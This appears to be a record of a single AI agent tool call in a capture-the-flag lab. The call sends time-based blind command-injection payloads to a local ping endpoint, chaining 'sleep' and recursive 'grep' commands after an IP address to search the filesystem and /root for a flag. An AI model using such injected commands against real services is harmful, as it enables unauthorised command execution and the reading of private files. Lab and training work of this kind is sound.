# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":6,"method":"POST","timeout":25,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; sleep 2; if grep -rqi 'flag{' / --include='*.py' 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -rqi 'flag{' / --include='*.txt' 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -rqi 'flag{' / --include='*.html' 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -rqi 'flag{' / --include='*.env' 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -rqi 'flag{' /root --include='*.py' --include='*.txt' 2\u003e/dev/null; then sleep 4; fi"]}},"identifier":"narrow_flag_extension"}
```

